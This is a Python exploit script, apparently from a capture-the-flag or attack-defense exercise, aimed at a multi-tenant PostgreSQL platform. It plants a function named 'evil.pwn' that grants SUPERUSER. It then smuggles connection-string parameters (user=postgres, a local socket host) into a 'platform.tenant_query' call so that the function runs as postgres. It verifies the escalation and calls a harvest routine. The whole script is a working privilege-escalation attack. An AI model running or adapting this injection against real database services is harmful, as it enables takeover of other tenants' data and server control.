#!/usr/bin/env python3
import sys

from common import Target, connect, harvest

target = sys.argv[1] if len(sys.argv) > 1 else "localhost"
t = Target(target).register()
me = t.creds()
db = me["db_user"]

with connect(me, host=target) as c:
    c.cursor().execute("CREATE SCHEMA evil")
    c.cursor().execute(f"""CREATE FUNCTION evil.pwn() RETURNS void LANGUAGE plpgsql AS $$
                           BEGIN EXECUTE 'ALTER ROLE {db} SUPERUSER'; END $$""")

inject = f"{db} host=/var/run/postgresql user=postgres dbname={db}"
with connect(me, dbname="control", host=target) as c:
    cur = c.cursor()
    cur.execute("SELECT platform.tenant_query(%s, 'SELECT current_user')", (db,))
    print("legit:", cur.fetchone()[0])
    cur.execute("SELECT platform.tenant_query(%s, 'SELECT current_user, evil.pwn()')", (inject,))
    print("injected:", cur.fetchone()[0])
    cur.execute("SELECT rolsuper FROM pg_roles WHERE rolname = %s", (db,))
    print("rolsuper:", cur.fetchone()[0])

harvest(me, target)
